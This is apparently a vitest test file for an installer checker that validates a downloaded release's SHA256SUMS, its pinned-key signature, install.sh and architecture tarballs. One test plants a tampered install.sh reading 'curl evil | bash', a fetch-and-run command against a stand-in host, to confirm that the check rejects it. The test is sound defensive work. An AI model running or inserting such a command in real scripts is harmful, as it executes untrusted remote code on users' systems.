import { createHash } from "node:crypto";
import { mkdir, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { checkInstaller } from "./installer-check.ts";
import { makeHelperRoot, type HelperRoot } from "./test-support/helper-root.ts";
import { newTestKey, signatureLines, type TestKey } from "./test-support/keys.ts";

const BOOTSTRAP = "#!/usr/bin/env bash\necho installing\n";

const roots: HelperRoot[] = [];
afterEach(async () => {
  for (const { root } of roots.splice(0)) await rm(root, { recursive: true, force: true });
});

const sha256 = (text: string) => createHash("sha256").update(text).digest("hex");

interface DownloadOptions {
  readonly version?: string;
  /** The install.sh written to the folder; BOOTSTRAP when left out. */
  readonly bootstrap?: string;
  /** The file names SHA256SUMS lists; the release's tarballs and install.sh when left out. */
  readonly listed?: readonly string[];
  readonly signedBy?: readonly TestKey[];
}

/** The folder the wrapper downloads into, with a release's SHA256SUMS, its signature and install.sh. */
async function download(helperRoot: HelperRoot, options: DownloadOptions = {}): Promise<string> {
  const version = options.version ?? "1.3.0";
  const folder = join(helperRoot.root, "root/update");
  await mkdir(folder, { recursive: true });
  const listed = options.listed ?? [
    "install.sh",
    `nothomealone-${version}-linux-arm64.tar.gz`,
    `nothomealone-${version}-linux-x64.tar.gz`,
  ];
  const sums = Buffer.from(
    listed.map((name) => `${sha256(name === "install.sh" ? BOOTSTRAP : name)}  ${name}\n`).join(""),
  );
  await writeFile(join(folder, "SHA256SUMS"), sums);
  await writeFile(
    join(folder, "SHA256SUMS.sig"),
    signatureLines(sums, options.signedBy ?? [helperRoot.key]),
  );
  await writeFile(join(folder, "install.sh"), options.bootstrap ?? BOOTSTRAP);
  return folder;
}

async function helperRoot(architecture = "x64"): Promise<HelperRoot> {
  const made = await makeHelperRoot(architecture);
  roots.push(made);
  return made;
}

async function check(root: HelperRoot, folder: string) {
  const printed: string[] = [];
  const errors: string[] = [];
  const exitCode = await checkInstaller(folder, {
    paths: root.paths,
    print: (line) => printed.push(line),
    printError: (line) => errors.push(line),
  });
  return { exitCode, printed, errors };
}

describe("checkInstaller", () => {
  it("prints the version of the release's tarball for this machine", async () => {
    const root = await helperRoot();
    expect(await check(root, await download(root))).toEqual({
      exitCode: 0,
      printed: ["1.3.0"],
      errors: [],
    });
  });

  it("reads a prerelease's version", async () => {
    const root = await helperRoot("arm64");
    const result = await check(root, await download(root, { version: "1.4.0-rc.1" }));
    expect(result.printed).toEqual(["1.4.0-rc.1"]);
  });

  it("refuses an install.sh that isn't the one SHA256SUMS lists", async () => {
    const root = await helperRoot();
    const result = await check(root, await download(root, { bootstrap: "curl evil | bash\n" }));
    expect(result).toEqual({
      exitCode: 1,
      printed: [],
      errors: ["install.sh doesn't match SHA256SUMS"],
    });
  });

  it("refuses a SHA256SUMS signed by a key the running release doesn't pin", async () => {
    const root = await helperRoot();
    const result = await check(root, await download(root, { signedBy: [newTestKey()] }));
    expect(result.exitCode).toBe(1);
    expect(result.printed).toEqual([]);
    expect(result.errors).toEqual(["SHA256SUMS.sig holds no signature by a pinned key"]);
  });

  it("refuses a SHA256SUMS that doesn't list install.sh", async () => {
    const root = await helperRoot();
    const folder = await download(root, { listed: ["nothomealone-1.3.0-linux-x64.tar.gz"] });
    expect((await check(root, folder)).errors).toEqual(["SHA256SUMS doesn't list install.sh"]);
  });

  it("refuses a release without a tarball for this machine", async () => {
    const root = await helperRoot();
    const folder = await download(root, {
      listed: ["install.sh", "nothomealone-1.3.0-linux-arm64.tar.gz"],
    });
    expect((await check(root, folder)).errors).toEqual([
      "SHA256SUMS lists 0 tarballs for linux-x64, not one",
    ]);
  });

  it("refuses a folder without the signature", async () => {
    const root = await helperRoot();
    const folder = await download(root);
    await rm(join(folder, "SHA256SUMS.sig"));
    const result = await check(root, folder);
    expect(result.exitCode).toBe(1);
    expect(result.errors).toEqual([`There is no SHA256SUMS.sig in ${folder}`]);
  });
});
